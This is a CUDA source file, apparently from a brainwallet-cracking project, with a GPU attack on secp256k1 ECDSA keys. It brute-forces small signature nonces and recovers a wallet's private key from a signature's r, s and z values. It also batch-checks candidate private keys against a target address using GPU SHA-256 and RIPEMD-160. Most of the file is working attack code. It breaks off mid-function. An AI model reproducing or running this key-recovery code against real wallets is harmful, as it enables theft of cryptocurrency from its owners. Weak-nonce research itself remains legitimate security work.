// brainwallet_cuda.cu — CUDA-accelerated k_sequential brute force for secp256k1
// RTX 3080: 8704 CUDA cores, sm_86.
// Each thread tests one k value: computes P = k*G via double-and-add (log2(k) ops),
// checks P.x == r, recovers d on hit.  2^20 threads → ~0ms on GPU vs ~3min on CPU.

#include "brainwallet.h"
#include "base58.h"
#include "wif.h"
#include <cuda_runtime.h>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>
#include <algorithm>
#include <fstream>

// ============================================================================
// Types
// ============================================================================
typedef unsigned long long u64;
typedef unsigned __int128  u128;
typedef unsigned int       u32;

// 256-bit field element: 4×u64 little-endian (v[0] = least significant)
struct fe_d { u64 v[4]; };

// Jacobian point (X:Y:Z)  —  affine = (X/Z², Y/Z³)
struct JacPt_d { fe_d X, Y, Z; int inf; };

// ============================================================================
// Device constants  (little-endian u64)
// ============================================================================

// P = FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF FFFFFFFE FFFFFC2F
__constant__ u64 C_P[4]   = { 0xFFFFFFFEFFFFFC2Full, 0xFFFFFFFFFFFFFFFFull,
                                0xFFFFFFFFFFFFFFFFull, 0xFFFFFFFFFFFFFFFFull };
// P - 2
__constant__ u64 C_PM2[4] = { 0xFFFFFFFEFFFFFC2Dull, 0xFFFFFFFFFFFFFFFFull,
                                0xFFFFFFFFFFFFFFFFull, 0xFFFFFFFFFFFFFFFFull };
// N = FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF BAAEDCE6 AF48A03B BFD25E8C D0364141
__constant__ u64 C_N[4]   = { 0xBFD25E8CD0364141ull, 0xBAAEDCE6AF48A03Bull,
                                0xFFFFFFFFFFFFFFFEull, 0xFFFFFFFFFFFFFFFFull };
// N - 2
__constant__ u64 C_NM2[4] = { 0xBFD25E8CD036413Full, 0xBAAEDCE6AF48A03Bull,
                                0xFFFFFFFFFFFFFFFEull, 0xFFFFFFFFFFFFFFFFull };
// Generator G
__constant__ u64 C_GX[4]  = { 0x59F2815B16F81798ull, 0x029BFCDB2DCE28D9ull,
                                0x55A06295CE870B07ull, 0x79BE667EF9DCBBACull };
__constant__ u64 C_GY[4]  = { 0x9C47D08FFB10D4B8ull, 0xFD17B448A6855419ull,
                                0x5DA4FBFC0E1108A8ull, 0x483ADA7726A3C465ull };

// secp256k1 fast reduction constant:  2^256 ≡ 2^32 + 977 = 0x1000003D1  (mod P)
#define SECP_C 0x1000003D1ULL

// ============================================================================
// Field arithmetic mod P
// ============================================================================

__device__ __forceinline__ bool fe_ge_p(const fe_d& a) {
    if (a.v[3] != C_P[3]) return a.v[3] > C_P[3];
    if (a.v[2] != C_P[2]) return a.v[2] > C_P[2];
    if (a.v[1] != C_P[1]) return a.v[1] > C_P[1];
    return a.v[0] >= C_P[0];
}

__device__ __forceinline__ fe_d fe_reduce_p(fe_d a) {
    if (fe_ge_p(a)) {
        u128 borrow = 0;
        for (int i = 0; i < 4; i++) {
            u128 d = (u128)a.v[i] - C_P[i] - borrow;
            a.v[i] = (u64)d;
            borrow  = (d >> 64) ? 1 : 0;
        }
    }
    return a;
}

__device__ __forceinline__ fe_d fe_add_d(const fe_d& a, const fe_d& b) {
    fe_d r;
    u128 c = 0;
    for (int i = 0; i < 4; i++) { c += (u128)a.v[i] + b.v[i]; r.v[i] = (u64)c; c >>= 64; }
    if (c) {
        // a+b >= 2^256: result = r + SECP_C  (since 2^256 ≡ SECP_C mod P)
        u128 acc = (u128)r.v[0] + SECP_C;
        r.v[0] = (u64)acc; acc >>= 64;
        for (int i = 1; i < 4; i++) { acc += r.v[i]; r.v[i] = (u64)acc; acc >>= 64; }
        return r;  // result ∈ [SECP_C, P-2], already reduced
    }
    return fe_reduce_p(r);
}

__device__ __forceinline__ fe_d fe_sub_d(const fe_d& a, const fe_d& b) {
    fe_d r;
    u128 borrow = 0;
    for (int i = 0; i < 4; i++) {
        u128 d = (u128)a.v[i] - b.v[i] - borrow;
        r.v[i] = (u64)d;
        borrow  = (d >> 64) ? 1 : 0;
    }
    if (borrow) {  // add P back
        u128 c = 0;
        for (int i = 0; i < 4; i++) { c += (u128)r.v[i] + C_P[i]; r.v[i] = (u64)c; c >>= 64; }
    }
    return r;
}

__device__ __forceinline__ fe_d fe_dbl_d(const fe_d& a) { return fe_add_d(a, a); }

// Multiply mod P  — schoolbook 4×4 + secp256k1 fast reduction (2^256 ≡ SECP_C mod P)
// Row-wise accumulation avoids u128 overflow (each step: prod+p[k]+carry < 2^128).
__device__ fe_d fe_mul_d(const fe_d& a, const fe_d& b) {
    u64 p[8] = {};
    for (int i = 0; i < 4; i++) {
        u64 carry = 0;
        for (int j = 0; j < 4; j++) {
            u128 prod = (u128)a.v[i] * b.v[j] + p[i+j] + carry;
            p[i+j]   = (u64)prod;
            carry     = (u64)(prod >> 64);
        }
        p[i+4] += carry;
    }

    u64 lo[4] = {p[0], p[1], p[2], p[3]};
    u64 hi[4] = {p[4], p[5], p[6], p[7]};

    // First reduction: T ≡ hi*SECP_C + lo  (mod P)
    u128 acc = 0;
    u64  r[5];
    for (int i = 0; i < 4; i++) {
        acc += (u128)lo[i] + (u128)hi[i] * SECP_C;
        r[i] = (u64)acc; acc >>= 64;
    }
    r[4] = (u64)acc;  // < SECP_C < 2^33

    // Second reduction: r[4]*2^256 ≡ r[4]*SECP_C  (mod P)
    acc  = (u128)r[0] + (u128)r[4] * SECP_C;
    r[0] = (u64)acc; acc >>= 64;
    acc += r[1]; r[1] = (u64)acc; acc >>= 64;
    acc += r[2]; r[2] = (u64)acc; acc >>= 64;
    acc += r[3]; r[3] = (u64)acc; acc >>= 64;
    if (acc) { acc = (u128)r[0] + acc * SECP_C; r[0] = (u64)acc; }

    fe_d res = { {r[0], r[1], r[2], r[3]} };
    return fe_reduce_p(res);
}

// a^exp mod P  (LSB-first binary exponentiation; exp is 4×u64 LE)
__device__ fe_d fe_pow_d(fe_d base, const u64 exp[4]) {
    fe_d result = { {1, 0, 0, 0} };
    for (int i = 0; i < 4; i++) {
        u64 w = exp[i];
        for (int bit = 0; bit < 64; bit++, w >>= 1) {
            if (w & 1ULL) result = fe_mul_d(result, base);
            base = fe_mul_d(base, base);
        }
    }
    return result;
}
__device__ __forceinline__ fe_d fe_inv_d(const fe_d& a) { return fe_pow_d(a, C_PM2); }
__device__ __forceinline__ bool fe_zero_d(const fe_d& a) {
    return (a.v[0]|a.v[1]|a.v[2]|a.v[3]) == 0;
}

// ============================================================================
// Jacobian point arithmetic  (secp256k1: a=0, b=7)
// ============================================================================

__device__ void jac_double_d(const JacPt_d& A, JacPt_d& R) {
    if (A.inf || fe_zero_d(A.Y)) { R.inf = 1; return; }
    fe_d X2 = fe_mul_d(A.X, A.X);
    fe_d W  = fe_add_d(fe_dbl_d(X2), X2);           // 3X²
    fe_d Y2 = fe_mul_d(A.Y, A.Y);
    fe_d S  = fe_dbl_d(fe_dbl_d(fe_mul_d(A.X, Y2))); // 4XY²
    fe_d B  = fe_dbl_d(fe_dbl_d(fe_dbl_d(fe_mul_d(Y2, Y2)))); // 8Y⁴
    fe_d W2 = fe_mul_d(W, W);
    R.X = fe_sub_d(W2, fe_dbl_d(S));
    R.Y = fe_sub_d(fe_mul_d(W, fe_sub_d(S, R.X)), B);
    R.Z = fe_dbl_d(fe_mul_d(A.Y, A.Z));
    R.inf = 0;
}

__device__ void jac_add_affine_d(const JacPt_d& P, const fe_d& qx, const fe_d& qy, JacPt_d& R) {
    if (P.inf) { R.X = qx; R.Y = qy; R.Z = {{1,0,0,0}}; R.inf = 0; return; }
    fe_d Z2  = fe_mul_d(P.Z, P.Z);
    fe_d U2  = fe_mul_d(qx, Z2);
    fe_d S2  = fe_mul_d(qy, fe_mul_d(Z2, P.Z));
    fe_d H   = fe_sub_d(U2, P.X);
    fe_d Rv  = fe_sub_d(S2, P.Y);
    if (fe_zero_d(H)) { if (fe_zero_d(Rv)) { jac_double_d(P,R); return; } R.inf=1; return; }
    fe_d H2   = fe_mul_d(H, H);
    fe_d H3   = fe_mul_d(H2, H);
    fe_d U1H2 = fe_mul_d(P.X, H2);
    R.X = fe_sub_d(fe_sub_d(fe_mul_d(Rv,Rv), H3), fe_dbl_d(U1H2));
    R.Y = fe_sub_d(fe_mul_d(Rv, fe_sub_d(U1H2, R.X)), fe_mul_d(P.Y, H3));
    R.Z = fe_mul_d(H, P.Z);
    R.inf = 0;
}

__device__ __forceinline__ bool jac_x_eq_d(const JacPt_d& P, const fe_d& r) {
    if (P.inf) return false;
    fe_d Z2  = fe_mul_d(P.Z, P.Z);
    fe_d rZ2 = fe_mul_d(r, Z2);
    return P.X.v[0]==rZ2.v[0] && P.X.v[1]==rZ2.v[1] &&
           P.X.v[2]==rZ2.v[2] && P.X.v[3]==rZ2.v[3];
}

// ============================================================================
// mod-N arithmetic  (used only on hit — no fast reduction needed)
// ============================================================================

__device__ __forceinline__ bool n_ge_n(const fe_d& a) {
    if (a.v[3] != C_N[3]) return a.v[3] > C_N[3];
    if (a.v[2] != C_N[2]) return a.v[2] > C_N[2];
    if (a.v[1] != C_N[1]) return a.v[1] > C_N[1];
    return a.v[0] >= C_N[0];
}
__device__ __forceinline__ fe_d n_reduce(fe_d a) {
    if (n_ge_n(a)) {
        u128 borrow = 0;
        for (int i = 0; i < 4; i++) {
            u128 d = (u128)a.v[i] - C_N[i] - borrow;
            a.v[i] = (u64)d; borrow = (d >> 64) ? 1 : 0;
        }
    }
    return a;
}

__device__ fe_d n_add_d(const fe_d& a, const fe_d& b) {
    fe_d r; u128 c = 0;
    for (int i=0;i<4;i++){c+=(u128)a.v[i]+b.v[i];r.v[i]=(u64)c;c>>=64;}
    return n_reduce(r);
}
__device__ fe_d n_sub_d(const fe_d& a, const fe_d& b) {
    fe_d r; u128 borrow=0;
    for(int i=0;i<4;i++){u128 d=(u128)a.v[i]-b.v[i]-borrow;r.v[i]=(u64)d;borrow=(d>>64)?1:0;}
    if(borrow){u128 c=0;for(int i=0;i<4;i++){c+=(u128)r.v[i]+C_N[i];r.v[i]=(u64)c;c>>=64;}}
    return r;
}

// Schoolbook mul mod N  (no fast reduction; N has no special form)
// 2^256 mod N = 2^256 - N  (since N < 2^256, N fits in 256 bits)
__constant__ u64 C_RN[4] = {    // 2^256 - N  (= 2^256 mod N)
    0x402DA1732FC9BEBFull, 0x4551231950B75FC4ull, 0x0000000000000001ull, 0ull
};
__device__ fe_d n_mul_d(const fe_d& a, const fe_d& b) {
    // Row-wise 4×4 schoolbook (avoids u128 overflow)
    u64 p[8]={};
    for(int i=0;i<4;i++){u64 cy=0;for(int j=0;j<4;j++){u128 prod=(u128)a.v[i]*b.v[j]+p[i+j]+cy;p[i+j]=(u64)prod;cy=(u64)(prod>>64);}p[i+4]+=cy;}

    // Reduce: q = p[4..7]*RN  (row-wise)
    u64 q[8]={};
    for(int i=0;i<4;i++){u64 cy=0;for(int j=0;j<4;j++){u128 prod=(u128)p[i+4]*C_RN[j]+q[i+j]+cy;q[i+j]=(u64)prod;cy=(u64)(prod>>64);}q[i+4]+=cy;}
    // q += p[0..3]
    u128 c=0; for(int i=0;i<4;i++){c+=(u128)q[i]+p[i];q[i]=(u64)c;c>>=64;}
    for(int i=4;i<8;i++){c+=(u128)q[i];q[i]=(u64)c;c>>=64;}

    // Second round: r = q[4..7]*RN
    u64 r2[8]={};
    for(int i=0;i<4;i++){u64 cy=0;for(int j=0;j<4;j++){u128 prod=(u128)q[i+4]*C_RN[j]+r2[i+j]+cy;r2[i+j]=(u64)prod;cy=(u64)(prod>>64);}r2[i+4]+=cy;}
    // r2 += q[0..3]; propagate carry into r2[4..7]
    c=0; for(int i=0;i<4;i++){c+=(u128)r2[i]+q[i];r2[i]=(u64)c;c>>=64;}
    for(int i=4;i<8;i++){c+=(u128)r2[i];r2[i]=(u64)c;c>>=64;}
    // Third reduction: r2[4] * C_RN (r2[5..7] == 0 since r2[4] <= 16)
    {u64 h=r2[4];if(h){u128 acc=(u128)r2[0]+(u128)h*C_RN[0];r2[0]=(u64)acc;acc>>=64;acc+=r2[1]+(u128)h*C_RN[1];r2[1]=(u64)acc;acc>>=64;acc+=r2[2]+(u128)h*C_RN[2];r2[2]=(u64)acc;acc>>=64;acc+=r2[3];r2[3]=(u64)acc;acc>>=64;if(acc){acc=(u128)r2[0]+C_RN[0];r2[0]=(u64)acc;acc>>=64;acc+=r2[1]+C_RN[1];r2[1]=(u64)acc;acc>>=64;acc+=r2[2]+C_RN[2];r2[2]=(u64)acc;acc>>=64;acc+=r2[3];r2[3]=(u64)acc;}}}

    fe_d res={{r2[0],r2[1],r2[2],r2[3]}};
    res = n_reduce(res); res = n_reduce(res);
    return res;
}

__device__ fe_d n_inv_d(fe_d a) {
    fe_d result={{1,0,0,0}}; fe_d base=a;
    for(int i=0;i<4;i++){u64 w=C_NM2[i];
        for(int bit=0;bit<64;bit++,w>>=1){
            if(w&1ULL) result=n_mul_d(result,base);
            base=n_mul_d(base,base);
        }
    }
    return result;
}

// ============================================================================
// Scalar multiplication: P = k * G  (k ≤ 2^20, fits in uint32)
// ============================================================================
__device__ JacPt_d scalar_mult_G_u32(u32 k) {
    JacPt_d R; R.inf = 1;
    fe_d Gx={{C_GX[0],C_GX[1],C_GX[2],C_GX[3]}};
    fe_d Gy={{C_GY[0],C_GY[1],C_GY[2],C_GY[3]}};
    for (int bit = 31; bit >= 0; bit--) {
        if (!R.inf) { JacPt_d D; jac_double_d(R,D); R=D; }
        if ((k >> bit) & 1u) { JacPt_d A; jac_add_affine_d(R,Gx,Gy,A); R=A; }
    }
    return R;
}

// ============================================================================
// Kernel output
// ============================================================================
struct KSeqOut {
    u64 d[4];    // private key LE u64; all-zero = not found
    u32 found_k;
};

// ============================================================================
// Setup kernel: compute r_inv = r^{N-2} mod N  (single thread, called once)
// ============================================================================
__global__ void k_seq_rinv_kernel(fe_d r, fe_d* out_rinv) {
    *out_rinv = n_inv_d(r);
}

// ============================================================================
// Main kernel: thread i tests k = i+1
// ============================================================================
__global__ void k_seq_kernel(fe_d r, fe_d s, fe_d z, fe_d r_inv,
                              u32 max_k, KSeqOut* out)
{
    u32 k = (u32)((u64)blockIdx.x * blockDim.x + threadIdx.x) + 1u;
    if (k > max_k) return;
    // Early exit if another thread already found the key
    if (out->d[0] || out->d[1] || out->d[2] || out->d[3]) return;

    JacPt_d P = scalar_mult_G_u32(k);
    if (!jac_x_eq_d(P, r)) return;

    // Recover d = (s*k - z) * r_inv  mod N
    fe_d k_fe = {{(u64)k, 0, 0, 0}};
    fe_d d    = n_mul_d(n_sub_d(n_mul_d(s, k_fe), z), r_inv);

    // Atomic store: only first thread to hit writes the result
    if (atomicCAS((unsigned long long*)&out->d[0], 0ULL, d.v[0]) == 0ULL) {
        out->d[1]   = d.v[1];
        out->d[2]   = d.v[2];
        out->d[3]   = d.v[3];
        out->found_k = k;
    }
}

// ============================================================================
// Host helpers
// ============================================================================

// Big-endian uint32[8] → little-endian u64[4]
static void be32_to_le64(const uint32_t be[8], fe_d& out) {
    for (int i = 0; i < 4; i++)
        out.v[i] = ((u64)be[6 - i*2] << 32) | (u64)be[7 - i*2];
}

// Little-endian u64[4] → 64-char hex string (big-endian digit order)
static std::string le64_to_hex64(const u64 v[4]) {
    static const char H[] = "0123456789abcdef";
    std::string s(64, '0');
    for (int i = 3; i >= 0; i--) {
        u64 w = v[i];
        int base = (3 - i) * 16;
        for (int j = 15; j >= 0; j--) { s[base+j] = H[w & 0xF]; w >>= 4; }
    }
    return s;
}

// Parse 64-char hex → big-endian uint32[8]
static bool hex64_to_be32(const std::string& h, uint32_t out[8]) {
    if (h.size() != 64) return false;
    for (int i = 0; i < 8; i++) {
        uint32_t v = 0;
        for (int j = 0; j < 8; j++) {
            char c = h[i*8+j];
            int n;
            if      (c>='0'&&c<='9') n=c-'0';
            else if (c>='a'&&c<='f') n=c-'a'+10;
            else if (c>='A'&&c<='F') n=c-'A'+10;
            else return false;
            v = (v<<4)|(u32)n;
        }
        out[i] = v;
    }
    return true;
}

// ============================================================================
// Public GPU API
// ============================================================================

BrainwalletResult cuda_k_sequential(
    const std::string& target_address,
    const std::string& r_hex,
    const std::string& s_hex,
    const std::string& z_hex,
    uint32_t max_k)
{
    BrainwalletResult empty;
    if (r_hex.size()!=64 || s_hex.size()!=64 || z_hex.size()!=64) return empty;

    uint32_t r_be[8], s_be[8], z_be[8];
    if (!hex64_to_be32(r_hex, r_be)) return empty;
    if (!hex64_to_be32(s_hex, s_be)) return empty;
    if (!hex64_to_be32(z_hex, z_be)) return empty;

    fe_d r_fe, s_fe, z_fe;
    be32_to_le64(r_be, r_fe);
    be32_to_le64(s_be, s_fe);
    be32_to_le64(z_be, z_fe);

    // Compute r_inv on GPU (single-thread setup kernel)
    fe_d* d_rinv = nullptr;
    cudaMalloc(&d_rinv, sizeof(fe_d));
    k_seq_rinv_kernel<<<1, 1>>>(r_fe, d_rinv);
    cudaDeviceSynchronize();
    fe_d h_rinv;
    cudaMemcpy(&h_rinv, d_rinv, sizeof(fe_d), cudaMemcpyDeviceToHost);
    cudaFree(d_rinv);

    // Allocate result buffer (zeroed = not found)
    KSeqOut* d_out = nullptr;
    cudaMalloc(&d_out, sizeof(KSeqOut));
    cudaMemset(d_out, 0, sizeof(KSeqOut));

    // Launch: one thread per k, 256 threads/block
    uint32_t threads = 256;
    uint32_t blocks  = (max_k + threads - 1) / threads;
    k_seq_kernel<<<blocks, threads>>>(r_fe, s_fe, z_fe, h_rinv, max_k, d_out);
    cudaDeviceSynchronize();

    KSeqOut h_out;
    cudaMemcpy(&h_out, d_out, sizeof(KSeqOut), cudaMemcpyDeviceToHost);
    cudaFree(d_out);

    if (!h_out.d[0] && !h_out.d[1] && !h_out.d[2] && !h_out.d[3]) return empty;

    // Verify on CPU (address derivation with SHA256+RIPEMD160)
    std::string d_hex = le64_to_hex64(h_out.d);
    return brainwallet_from_privkey_hex(target_address, d_hex);
}

// ============================================================================
// Full 256-bit scalar multiplication  P = d * G
// Used by batch privkey check and GPU brainwallet kernels.
// ============================================================================

__device__ JacPt_d scalar_mult_G_256(const fe_d& d) {
    JacPt_d R; R.inf = 1;
    fe_d Gx = {{C_GX[0], C_GX[1], C_GX[2], C_GX[3]}};
    fe_d Gy = {{C_GY[0], C_GY[1], C_GY[2], C_GY[3]}};
    // Process 256 bits MSB first: limb index 3 = most-significant u64
    for (int i = 3; i >= 0; i--) {
        u64 w = d.v[i];
        for (int bit = 63; bit >= 0; bit--) {
            if (!R.inf) { JacPt_d D; jac_double_d(R, D); R = D; }
            if ((w >> bit) & 1ULL) { JacPt_d A; jac_add_affine_d(R, Gx, Gy, A); R = A; }
        }
    }
    return R;
}

// ============================================================================
// GPU SHA-256  (fixed buffer: up to 119-byte input → 2 blocks max)
// ============================================================================

static __constant__ u32 C_K256[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};

__device__ __forceinline__ u32 rotr32_d(u32 x, int n) { return (x >> n) | (x << (32 - n)); }

__device__ void sha256_device(const uint8_t* data, int len, uint8_t out[32]) {
    // Supports inputs up to 119 bytes (2 SHA-256 blocks after padding)
    uint8_t msg[128];
    for (int i = 0; i < 128; i++) msg[i] = 0;
    for (int i = 0; i < len; i++) msg[i] = data[i];
    msg[len] = 0x80;
    int padded = ((len + 8) / 64 + 1) * 64;  // 64 or 128
    u64 bits = (u64)len * 8;
    // Big-endian length field at end of last block
    for (int i = 0; i < 8; i++) msg[padded - 1 - i] = (uint8_t)(bits >> (i * 8));

    u32 h0=0x6a09e667, h1=0xbb67ae85, h2=0x3c6ef372, h3=0xa54ff53a;
    u32 h4=0x510e527f, h5=0x9b05688c, h6=0x1f83d9ab, h7=0x5be0cd19;

    for (int off = 0; off < padded; off += 64) {
        u32 w[64];
        for (int i = 0; i < 16; i++)
            w[i] = ((u32)msg[off+i*4]   << 24) | ((u32)msg[off+i*4+1] << 16)
                 | ((u32)msg[off+i*4+2] <<  8) |  (u32)msg[off+i*4+3];
        for (int i = 16; i < 64; i++)
            w[i] = (rotr32_d(w[i-2],17) ^ rotr32_d(w[i-2],19) ^ (w[i-2]>>10))
                 + w[i-7]
                 + (rotr32_d(w[i-15],7) ^ rotr32_d(w[i-15],18) ^ (w[i-15]>>3))
                 + w[i-16];
        u32 a=h0,b=h1,c=h2,d=h3,e=h4,f=h5,g=h6,h=h7;
        for (int i = 0; i < 64; i++) {
            u32 t1 = h + (rotr32_d(e,6)^rotr32_d(e,11)^rotr32_d(e,25))
                       + ((e&f)^(~e&g)) + C_K256[i] + w[i];
            u32 t2 = (rotr32_d(a,2)^rotr32_d(a,13)^rotr32_d(a,22))
                       + ((a&b)^(a&c)^(b&c));
            h=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
        }
        h0+=a; h1+=b; h2+=c; h3+=d; h4+=e; h5+=f; h6+=g; h7+=h;
    }
    u32 hh[8] = {h0,h1,h2,h3,h4,h5,h6,h7};
    for (int i = 0; i < 8; i++) {
        out[i*4]   = (uint8_t)(hh[i] >> 24); out[i*4+1] = (uint8_t)(hh[i] >> 16);
        out[i*4+2] = (uint8_t)(hh[i] >>  8); out[i*4+3] = (uint8_t)(hh[i]);
    }
}

// ============================================================================
// GPU RIPEMD-160  (fixed buffer: up to 119-byte input → 2 blocks max)
// ============================================================================

static __constant__ int C_RL[80] = {
    0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,
    7,4,13,1,10,6,15,3,12,0,9,5,2,14,11,8,
    3,10,14,4,9,15,8,1,2,7,0,6,13,11,5,12,
    1,9,11,10,0,8,12,4,13,3,7,15,14,5,6,2,
    4,0,5,9,7,12,2,10,14,1,3,8,11,6,15,13
};
static __constant__ int C_SL[80] = {
    11,14,15,12,5,8,7,9,11,13,14,15,6,7,9,8,
    7,6,8,13,11,9,7,15,7,12,15,9,11,7,13,12,
    11,13,6,7,14,9,13,15,14,8,13,6,5,12,7,5,
    11,12,14,15,14,15,9,8,9,14,5,6,8,6,5,12,
    9,15,5,11,6,8,13,12,5,12,13,14,11,8,5,6
};
static __constant__ int C_RR[80] = {
    5,14,7,0,9,2,11,4,13,6,15,8,1,10,3,12,
    6,11,3,7,0,13,5,10,14,15,8,12,4,9,1,2,
    15,5,1,3,7,14,6,9,11,8,12,2,10,0,4,13,
    8,6,4,1,3,11,15,0,5,12,2,13,9,7,10,14,
    12,15,10,4,1,5,8,7,6,2,13,14,0,3,9,11
};
static __constant__ int C_SR[80] = {
    8,9,9,11,13,15,15,5,7,7,8,11,14,14,12,6,
    9,13,15,7,12,8,9,11,7,7,12,7,6,15,13,11,
    9,7,15,11,8,6,6,14,12,13,5,14,13,13,7,5,
    15,5,8,11,14,14,6,14,6,9,12,9,12,5,15,8,
    8,5,12,9,12,5,14,6,8,13,6,5,15,13,11,11
};
static __constant__ u32 C_KL_RMD[5] = {0x00000000,0x5A827999,0x6ED9EBA1,0x8F1BBCDC,0xA953FD4E};
static __constant__ u32 C_KR_RMD[5] = {0x50A28BE6,0x5C4DD124,0x6D703EF3,0x7A6D76E9,0x00000000};

__device__ static u32 rmd_fl_d(int grp, u32 x, u32 y, u32 z) {
    if (grp==0) return x^y^z;
    if (grp==1) return (x&y)|(~x&z);
    if (grp==2) return (x|~y)^z;
    if (grp==3) return (x&z)|(y&~z);
    return x^(y|~z);
}
__device__ static u32 rmd_fr_d(int grp, u32 x, u32 y, u32 z) {
    if (grp==0) return x^(y|~z);
    if (grp==1) return (x&z)|(y&~z);
    if (grp==2) return (x|~y)^z;
    if (grp==3) return (x&y)|(~x&z);
    return x^y^z;
}

__device__ void ripemd160_device(const uint8_t* data, int len, uint8_t out[20]) {
    uint8_t msg[128];
    for (int i = 0; i < 128; i++) msg[i] = 0;
    for (int i = 0; i < len; i++) msg[i] = data[i];
    msg[len] = 0x80;
    int padded = ((len + 8) / 64 + 1) * 64;
    u64 bits = (u64)len * 8;
    // RIPEMD-160 uses little-endian length
    for (int i = 0; i < 8; i++) msg[padded - 8 + i] = (uint8_t)(bits >> (i * 8));

    u32 h0=0x67452301, h1=0xEFCDAB89, h2=0x98BADCFE, h3=0x10325476, h4=0xC3D2E1F0;

    for (int off = 0; off < padded; off += 64) {
        u32 W[16];
        for (int i = 0; i < 16; i++)
            W[i] = (u32)msg[off+i*4]       | ((u32)msg[off+i*4+1] <<  8)
                 | ((u32)msg[off+i*4+2] << 16) | ((u32)msg[off+i*4+3] << 24);

        u32 al=h0, bl=h1, cl=h2, dl=h3, el=h4;
        u32 ar=h0, br=h1, cr=h2, dr=h3, er=h4;

        for (int j = 0; j < 80; j++) {
            int grp = j / 16;
            // Left chain
            {
                u32 T = al + rmd_fl_d(grp, bl, cl, dl) + W[C_RL[j]] + C_KL_RMD[grp];
                int s = C_SL[j];
                T = (T << s) | (T >> (32 - s));
                T += el;
                al = el; el = dl; dl = (cl << 10) | (cl >> 22); cl = bl; bl = T;
            }
            // Right chain
            {
                u32 T = ar + rmd_fr_d(grp, br, cr, dr) + W[C_RR[j]] + C_KR_RMD[grp];
                int s = C_SR[j];
                T = (T << s) | (T >> (32 - s));
                T += er;
                ar = er; er = dr; dr = (cr << 10) | (cr >> 22); cr = br; br = T;
            }
        }
        u32 T = h1 + cl + dr;
        h1 = h2 + dl + er; h2 = h3 + el + ar;
        h3 = h4 + al + br; h4 = h0 + bl + cr; h0 = T;
    }
    u32 hh[5] = {h0, h1, h2, h3, h4};
    for (int i = 0; i < 5; i++) {
        out[i*4]   = (uint8_t)(hh[i]);       out[i*4+1] = (uint8_t)(hh[i] >>  8);
        out[i*4+2] = (uint8_t)(hh[i] >> 16); out[i*4+3] = (uint8_t)(hh[i] >> 24);
    }
}

// ============================================================================
// Batch pubkey computation kernel (K_PLUS_D, K_EQUALS_D, K_MUL_D)
// One thread per candidate privkey: computes affine (px, py) on GPU
// ============================================================================

struct CandOut {
    u64 px[4], py[4];  // affine pubkey coordinates (little-endian u64)
    int inf;            // 1 = point at infinity (invalid privkey)
};

__global__ void batch_pubkey_kernel(const fe_d* candidates, int N, CandOut* out) {
    int tid = (int)((u64)blockIdx.x * blockDim.x + threadIdx.x);
    if (tid >= N) return;

    JacPt_d P = scalar_mult_G_256(candidates[tid]);
    if (P.inf) { out[tid].inf = 1; return; }

    // Jacobian → affine: x = X/Z², y = Y/Z³
    fe_d zi  = fe_inv_d(P.Z);
    fe_d zi2 = fe_mul_d(zi, zi);
    fe_d zi3 = fe_mul_d(zi2, zi);
    fe_d x   = fe_mul_d(P.X, zi2);
    fe_d y   = fe_mul_d(P.Y, zi3);

    for (int i = 0; i < 4; i++) { out[tid].px[i] = x.v[i]; out[tid].py[i] = y.v[i]; }
    out[tid].inf = 0;
}

// ============================================================================
// cuda_batch_check_candidates — host function
// Computes d*G for all candidates on GPU, derives addresses on CPU.
// ============================================================================

BrainwalletResult cuda_batch_check_candidates(
    const std::string& target_address,
    const std::vector<std::string>& d_hex_candidates)
{
    BrainwalletResult empty;
    int N = (int)d_hex_candidates.size();
    if (N == 0) return empty;

    std::vector<fe_d>  h_cands(N);
    std::vector<bool>  valid(N, false);
    for (int i = 0; i < N; i++) {
        uint32_t be[8];
        if (hex64_to_be32(d_hex_candidates[i], be)) {
            be32_to_le64(be, h_cands[i]);
            valid[i] = true;
        }
    }

    fe_d*    d_cands = nullptr;
    CandOut* d_out   = nullptr;
    cudaMalloc(&d_cands, (size_t)N * sizeof(fe_d));
    cudaMalloc(&d_out,   (size_t)N * sizeof(CandOut));
    cudaMemcpy(d_cands, h_cands.data(), (size_t)N * sizeof(fe_d), cudaMemcpyHostToDevice);
    cudaMemset(d_out, 0, (size_t)N * sizeof(CandOut));

    int threads = 256;
    int blocks  = (N + threads - 1) / threads;
    batch_pubkey_kernel<<<blocks, threads>>>(d_cands, N, d_out);
    cudaDeviceSynchronize();

    std::vector<CandOut> h_out(N);
    cudaMemcpy(h_out.data(), d_out, (size_t)N * sizeof(CandOut), cudaMemcpyDeviceToHost);
    cudaFree(d_cands);
    cudaFree(d_out);

    // CPU: derive address from GPU pubkey coords and compare
    for (int i = 0; i < N; i++) {
        if (!valid[i] || h_out[i].inf) continue;

        // Convert LE u64[4] → big-endian 32 bytes
        uint8_t px_bytes[32], py_bytes[32];
        for (int j = 0; j < 4; j++) {
            u64 wx = h_out[i].px[3 - j];   // MSB limb first
            u64 wy = h_out[i].py[3 - j];
            for (int k = 0; k < 8; k++) {
                px_bytes[j*8 + k] = (uint8_t)(wx >> (56 - k*8));
                py_bytes[j*8 + k] = (uint8_t)(wy >> (56 - k*8));
            }
        }
        int y_odd = (int)(h_out[i].py[0] & 1ULL);

        // Compressed pubkey → hash160 → address
